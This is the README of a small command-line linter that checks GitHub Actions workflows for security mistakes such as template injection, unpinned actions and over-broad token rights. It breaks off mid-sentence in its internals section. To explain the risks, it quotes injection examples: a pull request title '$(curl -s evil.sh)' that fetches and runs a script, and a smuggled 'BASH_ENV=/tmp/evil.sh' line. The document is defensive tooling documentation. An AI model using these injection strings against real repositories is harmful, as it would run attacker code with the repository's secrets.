# workflow-guard

A small command-line checker for **security mistakes in GitHub Actions workflows**: actions that
aren't pinned, a `GITHUB_TOKEN` with more rights than it needs, pull request titles pasted into
shell scripts, and a few more. It prints `file:line:column` findings and exits non-zero, so it can
run in CI or as a pre-commit check.

## Why

Workflows are code that runs with secrets and a token that can write to the repository, but they
rarely get reviewed like code. The mistakes are well documented (GitHub's own
[security hardening guide](https://docs.github.com/en/actions/security-for-github-actions/security-guides/security-hardening-for-github-actions),
the [WordPress workflow standards](https://developer.wordpress.org/coding-standards/wordpress-coding-standards/github-actions/))
and easy to check by machine.

This is a learning project. Mature tools already exist and go much further:
[actionlint](https://github.com/rhysd/actionlint) type-checks whole workflows and
[zizmor](https://github.com/zizmorcore/zizmor) is a full security auditor. workflow-guard is
deliberately small and readable: one file per concern, every rule explained below.

## Rules

| Id | Name | Severity | What it finds |
|----|------|----------|---------------|
| WG001 | unpinned-action | low for actions/* and github/*, high for other owners, medium for Docker tags | Actions and reusable workflows not pinned to a commit SHA |
| WG002 | missing-permissions | medium | No explicit GITHUB_TOKEN permissions |
| WG003 | write-all | high | 'permissions: write-all' |
| WG004 | template-injection | high; medium for inputs from unknown callers | Untrusted ${{ }} values (or inputs from unknown callers) inside run:, github-script or an action's script input |
| WG005 | pull-request-target | low; high with a checkout of the pull request | pull_request_target, especially with a checkout of the PR |
| WG006 | persisted-credentials | low | actions/checkout without persist-credentials: false |
| WG007 | untrusted-github-env | high; medium for inputs from unknown callers | Untrusted text written to $GITHUB_ENV or $GITHUB_PATH |
| WG008 | secrets-exposure | medium; high for toJSON(secrets) | Secrets pasted into scripts, toJSON(secrets), or 'secrets: inherit' to another repository |
| WG009 | workflow-run | high for a checkout of the triggering commit or artifacts in the workspace; medium for other artifact downloads | workflow_run that checks out or downloads artifacts of the triggering run |
| WG010 | comment-command | high for a checkout of the pull request; medium for a job with secrets | issue_comment jobs that check out the PR or use secrets without checking the commenter |
| WG011 | cache-poisoning | low; for an opened cache medium, high with a checkout of the outsider's code | Release jobs that restore a cache, or outsiders' runs allowed to write one |

`workflow-guard --explain WG004` prints the reason, an example with its fix, and how to accept a
finding.

### What each rule looks at

- **WG001 unpinned-action.** `uses:` with a tag or branch (`@v4`, `@main`), a short SHA, or no version. A tag can be moved to malicious code after you've reviewed it; a full 40-character commit SHA can't. Covers steps and reusable workflows (`jobs.<id>.uses`).
- **WG002 missing-permissions.** No `permissions:` at the top and at least one job without its own. The token then gets the repository's default, which may be read/write for everything. The finding says what each job needs, worked out from its steps (see [Which permissions a job needs](#which-permissions-a-job-needs)).
- **WG003 write-all.** `permissions: write-all` at workflow or job level, with the same advice.
- **WG004 template-injection.** `${{ github.event.pull_request.title }}` and other outsider-controlled values (issue/PR/comment text, branch names, commit messages) inside `run:`, `actions/github-script` or the script input of an action that runs one (see [Actions that run a script](#actions-that-run-a-script)). The value is pasted into the script before it runs, so a PR titled `$(curl -s evil.sh)` downloads and runs that script. Pass it through `env:` and use `"$TITLE"` instead. In a composite action or a reusable workflow (`on: workflow_call`), `${{ inputs.* }}` in `run:` is reported too (medium): the calling workflow may pass untrusted text. When the caller (a job or a step) is one of the checked files, what it really passes in `with:` decides instead (high for a PR title, nothing for clean values; see below). Detours are followed too: `env:`, `$GITHUB_ENV`, `$GITHUB_OUTPUT` and job outputs (see below).
- **WG005 pull-request-target.** `pull_request_target` runs with secrets even for pull requests from forks. Checking out the PR's head (`ref: ${{ github.event.pull_request.head.sha }}`, or a `refs/pull/...` ref) then runs a stranger's code with those secrets. A step whose `if:` (or its job's, or a needed job's) is false for a fork's pull request isn't reported: `github.event.pull_request.head.repo.full_name == github.repository`, `!github.event.pull_request.head.repo.fork`, an allow-list of `github.event.pull_request.author_association`, `github.event_name == 'push'` in a workflow with more triggers (see How it works). The reminder goes when every job keeps forks out.
- **WG006 persisted-credentials.** `actions/checkout` without `persist-credentials: false` leaves the token in `.git/config`, readable by every later step.
- **WG007 untrusted-github-env.** Untrusted text appended to `$GITHUB_ENV` or `$GITHUB_PATH` in `run:`, directly or through `env:`/shell variables (`echo "T=$TITLE" >> "$GITHUB_ENV"`). Every later step reads those files: a PR title with a line break such as `x` + newline + `BASH_ENV=/tmp/evil.sh` sets a variable that makes bash run the sender's script, and `$GITHUB_PATH` can put their directory first in `PATH`. No `${{ }}` in the script is needed for this, so WG004 alone doesn't catch it. Pass the value to the step that needs it via `env:` or a step output.
- **WG008 secrets-exposure.** `${{ secrets.X }}` pasted into `run:` or a github-script: the secret becomes part of the script text, quotes or `$` in it break the script, and `set -x`, an error message or a process listing can show it (GitHub's log masking only catches exact matches). Pass it through `env:` and use `"$X"`. Also `toJSON(secrets)` anywhere (every secret in one value) and `secrets: inherit` on a reusable workflow from another repository (all secrets handed to code that lives elsewhere). Passing a secret to an action's `with:` is fine.
- **WG009 workflow-run.** A `workflow_run` workflow runs with secrets and a write token, but the run that triggered it may have built a fork's pull request. Checking out `github.event.workflow_run.head_sha` (or `head_branch`, `head_repository`, `pull_requests`) runs the fork's code with those secrets; so does doing it in a script (`git checkout`, `git fetch`, `git switch`, `git reset`, `git pull`, `git worktree add` of the head, also through an `env:` variable, or `gh pr checkout` of its pull request). Its artifacts (`actions/download-artifact` with `run-id:`, `dawidd6/action-download-artifact`, `gh run download`, `downloadArtifact` in a github-script) are the fork author's files: unpacked into the workspace they can replace the repository's scripts and config that later steps run. Download to `${{ runner.temp }}` and treat the contents as data. A step whose `if:` (or its job's, or a needed job's) is false for a fork's run isn't reported: `github.event.workflow_run.head_repository.full_name == github.repository`, `github.event.workflow_run.event == 'push'`, `head_repository.fork == false`. When every workflow named under `on.workflow_run.workflows` is among the checked files and none runs on `pull_request` (or another `workflow_run`), nothing is reported: those runs only build this repository's own commits. A `branches:` filter under `on.workflow_run` doesn't change that and is named in the message: it matches the head branch of the fork's pull request, whose name the fork picks (`main` too).
- **WG010 comment-command.** `issue_comment` runs with secrets and a write token, and anyone who can comment (on a public repository: anyone) starts it. A `/test` or `/deploy` job that checks out the pull request (`ref: refs/pull/${{ github.event.issue.number }}/head`, a ref from a step or job output, `gh pr checkout`, `git fetch origin pull/N/head`) or uses secrets other than `GITHUB_TOKEN` must check who commented. Counted as a check: a job `if:` (or a step's, for that step) on `github.event.comment.author_association`, `github.actor` / `github.triggering_actor` or the commenter's login that is false for everyone who can't write (an allow-list such as `== 'OWNER'`, `contains(fromJSON('["OWNER","MEMBER"]'), ...)` or `contains(fromJSON(vars.MAINTAINERS), github.actor)`); a deny-list such as `author_association != 'NONE'` or `github.actor != 'renovate[bot]'` is not, and the message names who still gets in; a step that asks for the commenter's permission (`getCollaboratorPermissionLevel`, `gh api .../collaborators/<user>/permission`, `actions-cool/check-user-permission`, `xt0rted/slash-command-action`, `peter-evans/slash-command-dispatch` and similar) *and fails on a no*: `core.setFailed`, `throw` or `process.exit(1)` in a github-script, `exit 1` or a `| grep -q` that isn't the condition of an `if`/`&&`/`||` in a script, `actions-cool/check-user-permission` only with `error-if-missing: true`, `sushichop/action-repository-permission` not with `relax: true`, and not with `continue-on-error: true`, covers the steps after it (a checkout or secret before it is reported, and the message names the late check); if its own `if:` may be false for a stranger, it covers only the steps whose `if:` has the same condition (the same parts joined by `&&`), and a job that needs it only if the job's `if:` has that condition read through the job's outputs (`needs.<job>.outputs.<name>` carrying exactly `${{ steps.<id>.outputs.<x> }}`); a step that only reports the answer covers the steps whose `if:` reads it (`steps.<id>.outputs...`, `steps.<id>.outcome`) and the jobs whose `if:` reads it through a job output (`needs.<job>.outputs.<name>`), if that `if:` is false for every answer someone who can't write gets: nothing (a misspelt or unset output), `false`, `none` or `read`. So `== 'true'` counts but `!= 'false'` and a bare `steps.perm.outputs.ok` (the text `false` is true in an `if:`) don't, and the message names the answers that still get through; a bash script that looks at who commented and writes its answer to `$GITHUB_OUTPUT` (`echo "trusted=false" >> "$GITHUB_OUTPUT"`) is such a step too, with the outputs it really writes for a stranger; or such a check in a job it `needs:` (anywhere in that job: when it fails, this job doesn't run). A check that stops the job or a needed job holds only for what doesn't run after a failure: a later step or a dependent job whose `if:` calls `always()`, `failure()` or `cancelled()` (`${{ !cancelled() }}` too) still runs for a stranger, unless the rest of its `if:` stops them (`always() && needs.gate.result == 'success'`), and the message names the function. The message names a weak `if:` in a needed job, and a permission step whose answer nothing waits for. Matching the comment's text (`startsWith(github.event.comment.body, '/test')`) is not a check, and the message says so. Also counted: a step that fails whenever it runs (`exit 1`, `core.setFailed`) with an `if:` that is true for every no a reporting step before it gives (`if: steps.perm.outputs.require-result != 'true'` then `run: exit 1`), and an `if:` that is never true for a comment (`github.event_name == 'push'`; in a run started by a comment `github.event_name` is `issue_comment`). Also a bash `run:` script that looks at who commented (through `${{ }}` or an `env:` variable it uses) and exits non-zero for every commenter who can't write, in a step that always runs (`case "$ASSOC" in OWNER|MEMBER|COLLABORATOR) ;; *) exit 1 ;; esac`); one that lets some through (a deny-list, an extra rule for pull request authors) is named in the message. A script only counts as a checkout when a git command (`fetch`, `checkout`...) or `gh pr checkout` is on the line with the pull request's ref: `echo "REF=refs/pull/..." >> $GITHUB_ENV` checks nothing out.
- **WG011 cache-poisoning.** A release built from the Actions cache: a job that restores a cache (`actions/cache`, `actions/setup-node` with `cache:`, `Swatinem/rust-cache`, `docker/build-push-action` with `cache-from: type=gha`, ...) and then publishes (`npm publish`, `gh release upload`, `pypa/gh-action-pypi-publish`, a pushed image, ...), or whose artifacts another job publishes. The halves may be in different files: local actions and called workflows are followed, with the inputs their caller passes, and the finding is where they come together. All runs on the default branch share one cache, so what a compromised dependency left there in a test run ends up in the release. Build releases without it: `cache-mode: none` on the job. Also `cache-mode: write` (or `write-only`) on a job that anyone can start (`pull_request_target`, `issue_comment`, `workflow_run`, `issues`, `discussion`, `discussion_comment`, `commit_comment`, `watch`, `fork`): GitHub gives those runs a [read-only cache](https://docs.github.com/en/actions/reference/workflows-and-actions/dependency-caching) unless the workflow says otherwise.

### Actions that run a script

Some actions take a script as an input and run it: on the runner, in a container, or on a server
over SSH. `${{ }}` there is pasted into the code just like in `run:`, so WG004 and WG008 check
these inputs too (names without case, any version), and the message names the action:

| Action | Inputs |
|--------|--------|
| `actions/github-script` | `script` |
| `appleboy/ssh-action` | `script` |
| `garygrossgarten/github-action-ssh`, `google-github-actions/ssh-compute` | `command` |
| `addnab/docker-run-action` | `run` |
| `uraimo/run-on-arch-action` | `run`, `install`, `setup` |
| `nick-fields/retry` (and its old name `nick-invision/retry`) | `command`, `on_retry_command`, `new_command_on_retry` |
| `Wandalen/wretry.action` | `command` |
| `azure/cli`, `azure/powershell` | `inlineScript` |
| `cypress-io/github-action` | `build`, `start`, `command`, `install-command` |
| `mathiasvr/command-output` | `run` |
| `jannekem/run-python-script-action` | `script` |

For SSH and container actions the step's `env:` doesn't reach the script by itself; the message
says how to pass a variable there (`envs:` for `appleboy/ssh-action`, `options: -e NAME` for
`addnab/docker-run-action`, ...). The list lives in `src/workflow_guard/scripts.py`.

**Your own actions.** An in-house action that runs an input as a script isn't on the list.
Name it with `--script-input owner/repo:input` (several inputs separated by commas, the option
repeated for more actions; a path inside the repository works too, `my-org/actions/deploy:run`),
or with the action's `script-inputs` input:

```yaml
- uses: Gallileee/workflow-guard@<sha>  # vX.Y.Z
  with:
    script-inputs: |
      my-org/deploy:commands
      my-org/actions/notify:message,on_failure
```

Those inputs are then checked like `run:` by WG004 and WG008; for a listed action the inputs
are added to its own.

### Actions too

Besides workflows, workflow-guard reads **action metadata files** (`action.yml`), recognised by
their `runs:` key:

- Composite actions (`using: composite`): the steps under `runs.steps` get WG001, WG004 and
  WG006, like a job's steps. WG002/WG003 don't apply (an action has no `permissions:`; it runs
  with the caller's token) and neither does WG005 (no triggers).
- Docker actions: `runs.image: docker://name:tag` is WG001 (medium), like a Docker `uses:`.
  `image: Dockerfile` is built from the action's own repository and is fine.
- JavaScript actions (`using: node24`) have nothing to check in their metadata.

Without arguments it checks `.github/workflows/`, an `action.yml` at the repository root (a
repository that *is* an action) and local actions in `.github/actions/<name>/action.yml`.
`--fix` pins the steps of composite actions as well.

## Use it in your repository

### As a GitHub Action

```yaml
# .github/workflows/workflow-guard.yml
name: workflow-guard
on:
  pull_request:
    paths: [".github/workflows/**"]
  push:
    branches: [main]
permissions:
  contents: read
jobs:
  check:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1  # v7.0.1
        with:
          persist-credentials: false
      - uses: Gallileee/workflow-guard@v0.4.0   # better: pin the commit SHA, see below
```

Findings show up as annotations on the workflow lines of the pull request (`::error` for high,
`::warning` for medium, `::notice` for low) and the step fails. No extra permissions are needed,
and it works in private repositories too.

Pin the action to a commit like any other: `workflow-guard --fix` turns `@v0.4.0` into
`@<sha>  # v0.4.0` for you.

| Input | Default | Meaning |
|-------|---------|---------|
| `paths` | `""` (`.github/workflows`) | files or directories, separated by spaces or new lines |
| `format` | `github` | `github` (annotations), `text`, `json` or `sarif` |
| `output` | `""` | write the report to this file instead of the log |
| `fail-on` | `""` (the settings file's, else `low`) | fail the step on findings at this level or above |
| `min-severity` | `""` (the settings file's, else `low`) | hide findings below this level |
| `config` | `""` (`.github/workflow-guard.yml` if there is one) | settings file; `none` reads none (see [Settings file](#settings-file)) |
| `ignore` | `""` | comma-separated rule ids, e.g. `WG006`; added to the settings file's |
| `baseline` | `""` (the settings file's) | findings accepted earlier; only new ones are reported (see [Baseline](#baseline)) |
| `script-inputs` | `""` | your own actions that run an input as a script: `owner/repo:input[,input]`, separated by spaces or new lines (see [Actions that run a script](#actions-that-run-a-script)) |
| `python-version` | `3.12` | Python that runs the tool; the job's own Python isn't changed |

How the action is built (`action.yml`, a composite action):

- `actions/setup-python` with `update-environment: false`, so the tool's Python stays off the
  job's `PATH` and can't break the caller's own Python setup.
- The action installs its own checkout (the exact commit you pinned) into a virtual environment
  in `$RUNNER_TEMP`, not a package from PyPI that could change under the same version.
- Inputs reach the shell through `env:`, never as `${{ inputs.x }}` inside `run:` (that would be
  the template injection WG004 reports), and the paths come after `--`, so a path can't turn
  into an option such as `--fix`.
- CI runs it on Ubuntu and Windows (the `action` job), against this repository and a deliberately
  unsafe fixture.

### Settings file

Instead of repeating options in the workflow, the pre-commit configuration and your shell, put
them in `.github/workflow-guard.yml` (or `.yaml`):

```yaml
ignore: [WG006]                 # rule ids, a list or "WG006, WG002"
min-severity: low               # low, medium, high
fail-on: medium
script-inputs:                  # your own actions that run an input as a script
  - my-org/deploy:commands
baseline: .github/workflow-guard-baseline.json  # from the repository root
```

All three ways of running workflow-guard read it: the command line and the pre-commit hook look
in the current folder and the folders above it, up to the repository root, and the action runs
in the checked-out repository. Options given directly win (`--fail-on high` over `fail-on:`);
`ignore` and `script-inputs` from both are combined. `--config FILE` (the action's `config`
input) names another file, `--no-config` (`config: none`) reads none. An unknown key, rule id or
level stops the run with an error (exit 2), so a typo can't silently switch a setting off. The
file isn't a workflow and isn't checked as one.

### Baseline

An older repository may have dozens of findings on the first run. A baseline accepts those and
lets the check fail on new ones from the first day:

```bash
workflow-guard --write-baseline     # saves today's findings, .github/workflow-guard-baseline.json
```

Commit the file and name it in the settings file (`baseline: .github/workflow-guard-baseline.json`),
with `--baseline FILE` or with the action's `baseline` input. From then on:

- Only findings that aren't in it are reported and counted for `--fail-on`, in every format. The
  summary says how many the baseline hides.
- A finding is recognised by its file, rule, severity and message, not by its line, so edits above
  it don't bring it back. One that gets more severe is new, and so is one that covers more: another
  secret in a WG010 job, another job under a `cache-mode: write` (the entry's `about`).
- If a file has more findings of one kind than the baseline, all of that kind are shown: they
  can't be told apart. For the same reason, replacing one with an identical one elsewhere in the
  file isn't noticed.
- When old findings are fixed, the run says so; `--write-baseline` again removes them. It keeps
  what it says about files, rules and severities the run didn't look at.
- A missing or broken baseline stops the run with exit code 2. A new version of workflow-guard may
  word a message differently; its findings then show up once more, until you write the baseline again.

The baseline is a readable JSON file: a pull request that adds to it shows what is being accepted.
It can also hide a finding the same pull request introduces, so have its changes reviewed, for
example with a `CODEOWNERS` line (it takes effect where the branch requires a code owner's review):

```
/.github/workflow-guard-baseline.json @your-org/security
```

### As a pre-commit hook

```yaml
# .pre-commit-config.yaml
repos:
  - repo: https://github.com/Gallileee/workflow-guard
    rev: v0.4.0
    hooks:
      - id: workflow-guard
```

[pre-commit](https://pre-commit.com) installs the tool in its own environment and runs it on the
workflow and action files a commit changes (`.github/workflows/*.yml`, `action.yml` and
`.github/actions/**/action.yml`, also as `.yaml`).

## Install

Needs Python 3.10+.

```bash
git clone https://github.com/Gallileee/workflow-guard.git
cd workflow-guard
python -m venv .venv
.venv/bin/pip install -e ".[dev]"      # Windows: .venv\Scripts\pip install -e ".[dev]"
```

## Usage

```bash
workflow-guard                          # checks .github/workflows and action.yml files here
workflow-guard path/to/ci.yml other/dir # files or directories
workflow-guard --format json            # machine-readable output
workflow-guard --format github          # annotations, inside a GitHub Actions step
workflow-guard --format sarif --output results.sarif  # for GitHub code scanning
workflow-guard --min-severity medium    # hide low findings
workflow-guard --fail-on high           # show everything, but only fail on high
workflow-guard --ignore WG006           # skip rules
workflow-guard --script-input my-org/deploy:commands  # an action of yours that runs an input
workflow-guard --config ci/wg.yml       # another settings file (--no-config: none)
workflow-guard --write-baseline         # accept today's findings (see Baseline)
workflow-guard --baseline FILE          # report only what isn't in FILE
workflow-guard --explain WG004          # what a rule finds, an example and its fix (no id: the list)
workflow-guard --list-rules
workflow-guard --fix                    # repair WG001-WG004, WG006 and WG008 (rewrites the files)
workflow-guard --diff                   # show what --fix would change, write nothing
```

Example (from a real repository):

```
.github/workflows/server.yml:8:1: WG002 [medium] no 'permissions:' at the top or in job(s) test; ...
.github/workflows/server.yml:12:15: WG001 [low] 'actions/checkout@v7' points to a tag or branch that can be moved; ...
```

To accept a finding on one line, add a comment there:

```yaml
- uses: actions/checkout@v4  # workflow-guard: ignore[WG001, WG006]
```

### Repairing findings: `--fix`

`workflow-guard --fix` repairs six of the rules in place; `--diff` prints the same changes and writes
nothing (exit code 1 if there are any). `--ignore` leaves rules out: `--fix --ignore WG001` needs no network.

| Rule | What `--fix` does |
|------|-------------------|
| WG001 | pins the action to the commit of its tag (see [Pinning](#pinning-actions-automatically)) |
| WG002, WG003 | writes the `permissions:` each job needs (see [below](#which-permissions-a-job-needs)) |
| WG004, WG008 | moves the `${{ }}` from the script to the step's `env:` and reads the variable |
| WG006 | adds `persist-credentials: false` |

```diff
       - name: Tell the chat
+        env:
+          PULL_REQUEST_TITLE: ${{ github.event.pull_request.title }}
+          SECRET_CHAT_TOKEN: ${{ secrets.CHAT_TOKEN }}
         run: |
-          curl -H "Authorization: Bearer ${{ secrets.CHAT_TOKEN }}" \
-            -d '{"text": "New: ${{ github.event.pull_request.title }}"}' https://chat.example.com
+          curl -H "Authorization: Bearer $SECRET_CHAT_TOKEN" \
+            -d '{"text": "New: '"$PULL_REQUEST_TITLE"'"}' https://chat.example.com
```

The quotes depend on where the value stands: plain, in `"..."`, in `'...'`, in a heredoc, inside
`$(...)`. In `actions/github-script`, `'${{ x }}'` becomes `process.env.X` and `${{ toJSON(x) }}`
becomes `JSON.parse(process.env.X)`. A finding is left alone, and the reason printed, when

- **the value could still run as code**: in `eval`, `ssh`, `bash -c`, `sed`, `make`, a calculation
  (`$((X + 1))` runs the command in `a[$(command)]`), text piped into a shell, or a file that isn't
  plainly data. A value that is only passed to a command, as in `curl -d "$X"`, is judged by that command.
  One that is kept (in a variable, a file, a function's arguments, a loop) moves only if nothing in the
  script runs text that isn't written there word for word;
- **the script would change its meaning**: an input without quotes that may be several arguments
  (`npm test ${{ inputs.args }}`) or a pattern for file names, a `for` list, an array, a pattern after `=~`, a heredoc with a
  quoted delimiter, `$((...))`, backquotes;
- **the shell isn't known to be bash or sh**: PowerShell steps, and runners that may be Windows;
- **the checkout's token may be needed** (WG006): `permissions:` missing or with `contents: write`, a
  `token:`, `submodules:` or `sparse-checkout:` input, a step with `git push`, `git fetch` or the like,
  a local action, or one known to push.

A new variable gets a name that tools don't read. It is `SECRET_GH_TOKEN` rather than `GH_TOKEN`, because
`gh auth login` refuses to run when that one is set, and `IN_PATH` rather than `PATH`. Everything else
in the file stays as it was, and the result is parsed again: it has to be the old workflow plus exactly
these changes, or nothing is written.

Read the diff before you commit it. What a script of yours or an action does with a value isn't visible
here, and in a private repository an action that fetches with the checkout's token needs that token.

### Which permissions a job needs

```diff
+permissions:
+  contents: read
+
 jobs:
   test:
     ...
   release:
     runs-on: ubuntu-latest
+    permissions:
+      contents: write
     steps:
       - uses: softprops/action-gh-release@...
```

The `GITHUB_TOKEN` can reach code in four ways, and each shows in the workflow: an action's input (given, or by default), the
`github` of `actions/github-script`, an `env:` or a `${{ }}` in a script, and the credentials `actions/checkout` leaves for git.
workflow-guard follows them and looks up what is done with the token:

- about 230 widely used actions in a table (`token_uses.py`), made from their `action.yml` files and READMEs;
- `github.rest.issues.addLabels(...)`, `github.request('POST /repos/...')`, `gh api` and `curl` by GitHub's own table of
  permissions per REST call (`api.py`, generated by `scripts/api_permissions.py`); other `gh` commands by a table;
- `github.graphql(...)` and `gh api graphql -f query='...'` by the types the query reads (see below);
- `git push`, `npm publish`, `docker login ghcr.io`, steps that sign in with OIDC (`id-token: write`);
- local actions, called workflows, scripts of `package.json` and files a github-script `require`s are read too.

A token of your own (`token: ${{ secrets.PAT }}`) needs no permissions, so those calls don't count. Comments and labels take
`issues` or `pull-requests`, whichever the workflow's events are about, and both when they don't say.

With the token in reach, every command has to be a known one (`token_commands.py`), and may name the token only where it is looked at:
in `gh`, `curl`, `git` or a login. With only git's credentials in reach, compilers, linters and test runners are trusted not to push;
shell scripts and the scripts of `package.json` are read; and where any other program of the project runs (`make`, `python x.py`,
`gradlew`), no file of the repository may push or name a tool that does, because what the program calls can't be seen.
As soon as something isn't understood (an action not in the table, a GraphQL query put together from parts, a program nobody listed), the finding names
it with its line, and `--fix` leaves the file's permissions alone. It also adds none to a reusable workflow: one that asks for
more than its caller allows doesn't start.

On 654 public workflows, the jobs that already have `permissions:` were compared with what comes out here: of 769 jobs that are
understood, 291 are the same. The other differences were read in part, all those that looked like something missed here: most
are permissions their authors grant and nothing uses, or a workflow-level grant meant for another job. Still, **read the diff and watch the first run**: a missing permission fails
with `Resource not accessible by integration`.

**GraphQL.** GitHub publishes no list of permissions for GraphQL, only the schema. So the query is parsed and followed through the
schema (`graphql_types.py`, cut out of the public one by `scripts/graphql_types.py`), and every type on the way has a permission:

```graphql
query($owner: String!, $name: String!, $n: Int!) {
  repository(owner: $owner, name: $name) {
    pullRequest(number: $n) {                  # pull-requests: read
      commits(last: 1) { nodes { commit {      # contents: read
        statusCheckRollup { state }            # checks: read, statuses: read
      } } }
    }
  }
}
```

The permissions were [measured](https://github.com/Gallileee/workflow-guard/blob/main/docs/graphql-permissions.md) with jobs that each had another set of them. Some are hard to guess:
`resolveReviewThread` and the draft mutations need `contents: write` next to `pull-requests: write`, and `closingIssuesReferences`
is silently empty without `issues: read`. A mutation that wasn't measured, a field outside the table and a query whose text isn't in the
script are named as not understood. Reading errs on the side of more.

### Pinning actions automatically

For WG001, `--fix` looks up the commit each tag or branch points to right now and rewrites the line:

```diff
-      - uses: actions/checkout@v7
+      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1  # v7
```

- Only the `uses:` value and the end of its line change. Comments, quotes, indentation and
  Windows line endings stay as they were; an existing comment becomes `# v7; old comment`.
- The new comment follows the file's style, so a formatter check doesn't fail afterwards.
  Prettier writes one space before `#` (`@<sha> # v7`), yamllint wants two (`@<sha>  # v7`).
  In this order:
  1. `--comment-spaces N`, if given;
  2. the gap the file's own end-of-line comments use most (a tie goes to two spaces);
  3. one space if the repository uses Prettier (a `.prettierrc*` / `prettier.config.*` file,
     or `prettier` in `package.json`), found by walking up to the folder with `.git`;
  4. two spaces.
- The version stays in the comment, so Dependabot and Renovate can keep updating pinned actions.
- It uses `GET /repos/{owner}/{repo}/commits/{ref}` with the `application/vnd.github.sha` media
  type, which answers with just the SHA. Lookups are cached per run.
- GitHub allows 60 anonymous API requests an hour. Set `GITHUB_TOKEN` or `GH_TOKEN` for more, e.g.
  `GH_TOKEN=$(gh auth token) workflow-guard --fix`. The token is only sent to api.github.com.
- Lines with `# workflow-guard: ignore[WG001]`, local actions, actions without a version and
  Docker images are left alone. A tag that can't be found is reported and its line kept.
- Review the diff before committing: `--fix` trusts what the tag points to today, so it pins
  whatever is there now. Check that the action is one you meant to use.

### Code scanning (SARIF)

`--format sarif` writes [SARIF 2.1.0](https://docs.oasis-open.org/sarif/sarif/v2.1.0/sarif-v2.1.0.html),
which GitHub code scanning reads. The findings then appear in the repository's Security tab and as
annotations on the lines a pull request changes. Use `--output FILE` rather than `>`: PowerShell's
redirection writes UTF-16, which the upload rejects.

```yaml
jobs:
  workflow-guard:
    runs-on: ubuntu-latest
    permissions:
      contents: read
      security-events: write   # needed to upload results
    steps:
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1  # v7.0.1
        with:
          persist-credentials: false
      - uses: Gallileee/workflow-guard@v0.4.0   # pin the commit SHA (workflow-guard --fix)
        with:
          format: sarif
          output: results.sarif
          fail-on: high
      - uses: github/codeql-action/upload-sarif@33d7b85da1a04171e211befe2c739303b9a4c066  # v4.39.3
        if: always()
        with:
          sarif_file: results.sarif
          category: workflow-guard
```

How the report maps to code scanning:

- Severity becomes the SARIF `level`: high = `error`, medium = `warning`, low = `note`. It's set per
  result because WG001 and WG005 vary per finding; that's also why the rules carry no
  `security-severity` score (GitHub reads that per rule, not per result).
- Every rule has a description and help text, shown on the alert page.
- Each result has its own `partialFingerprints` value, a hash of rule, file and message without
  the line number. An alert therefore stays the same alert when lines above it move, and is closed
  when the problem is fixed. Two identical problems in one file are told apart by their order.
- Paths are relative to where you run the tool (`%SRCROOT%`), so run it from the repository root.
- Files that can't be parsed are listed as tool notifications, and the run is marked
  unsuccessful, instead of just missing from the report.

This repository's own CI uploads its results the same way (the `code-scanning` job, which runs
the CLI directly). Code scanning needs a public repository or GitHub Advanced Security; the
default `format: github` annotations work everywhere.

Exit codes: `0` nothing at or above `--fail-on` (default `low`), `1` findings, `2` a file couldn't
be read or parsed, or bad arguments.

## How it works

- Workflows are read with PyYAML's `compose`, which gives **nodes** with line and column numbers
  instead of plain dicts. That's what makes `file:line:column` possible, and it also avoids a
  classic YAML 1.1 trap: `yaml.safe_load` turns the key `on` into the boolean `True`.
  libyaml does the parsing where PyYAML has it, except for texts it may read differently from
  PyYAML's own parser (tabs, tags, explicit `?` keys and a few more: `compose.py`).
- Each rule is a function `Workflow -> Iterator[Finding]` in `rules.py`, registered in `RULES`.
- `${{ }}` expressions are **parsed**, not matched with regular expressions (`expressions.py`):
  a small lexer splits them into tokens, and property accesses become normalized paths, so
  `github.event['pull_request']['title']`, `GITHUB.EVENT.PULL_REQUEST.TITLE` and
  `github.event.pull_request.title` are the same thing (GitHub ignores case), and
  `commits[0].message` matches `commits.*.message`. A quoted string such as
  `'github.head_ref'` is text, not a context, and a `}}` inside it doesn't end the expression.
  `toJSON(github.event)` is reported too: it prints every field, titles and bodies included.
  The paths are then compared with a list of outsider-controlled fields.
- WG010 **evaluates** a job's `if:` (`conditions.py`): a small parser (`!` > comparisons > `&&`
  > `||`) and an evaluator with three-valued logic. The condition is evaluated once for each
  `author_association` of people who can't write (`CONTRIBUTOR`, `FIRST_TIME_CONTRIBUTOR`,
  `FIRST_TIMER`, `MANNEQUIN`, `NONE`), with the commenter's login set to a *stranger* (equal to
  no login in the workflow) and everything else unknown. `x && false` is false whatever `x` is;
  `x && true` is unknown. Only a condition that is certainly false for all five keeps strangers
  out.
- WG005 and WG009 evaluate `if:` for a **fork** (`conditions.FORK_PR`, `FORK_RUN`): the head
  repository's name and owner are a stranger's (never equal to `github.repository`, the base
  repository or `github.repository_owner`), `head.repo.fork` is true, the pull request's author
  and `github.actor` are strangers, `author_association` each association that can't write,
  `github.event.workflow_run.event` is `pull_request` and `github.event_name` the trigger.
  A label check (`contains(github.event.pull_request.labels.*.name, 'safe to test')`) isn't a
  guard: the label stays when the fork pushes new commits. A job that needs a guard job is
  guarded too, unless its `if:` runs it anyway (`always()`, as for WG010). When a guard is there
  but doesn't hold, the message says why (`_fork_note`): an `author_association` deny-list (and
  who it still lets in), a label, only the triggering run's `conclusion`, a check of the head
  repository or author that is still true for a fork, or an `always()` that runs the job (or a
  job it needs) past its guard job.
- WG010 knows that a check with its own `if:` may be **skipped** (`_Stop.sure` in `rules.py`):
  unless that `if:` is true for every stranger, it covers only later steps whose `if:` contains
  every part of it (`a && b` covers `a && b && c`, not `a` or `a || b`). The same goes for a
  job that needs the job with the check: its `if:` must have the check's condition, with each
  `steps.<id>.outputs.<x>` read as the job output that carries exactly that value. Otherwise the
  needed job may succeed for a stranger, and the message says the check may be skipped.
- WG010 sorts permission steps (`_permission_check` in `rules.py`) into ones that **fail** on a
  no, which stop the whole job, and ones that only **report** the answer in an output, which
  protect only the steps and jobs whose `if:` reads that output. The action list records which
  input switches failing on or off (`error-if-missing`, `relax`). A step that fails covers the
  steps after it in its job. An `if:` that reads a reported answer is evaluated like a
  commenter check, once for each answer a commenter who can't write may get (`NO_ANSWERS` in
  `conditions.py`: empty, `false`, `none`, `read`), with `steps.<id>.outcome` set to `success`
  (or `failure` for a step that would fail but has `continue-on-error`). Through a job output
  the output's own expression is evaluated first (`may_pass`, `text_value`). It has to be false
  for all of them: an `if:` that fails closed when the output is missing.
- WG010 knows that a failed step or job stops only what has no **status function** in its `if:`
  (GitHub puts `success() &&` in front of every other `if:`). For a step after one that fails on
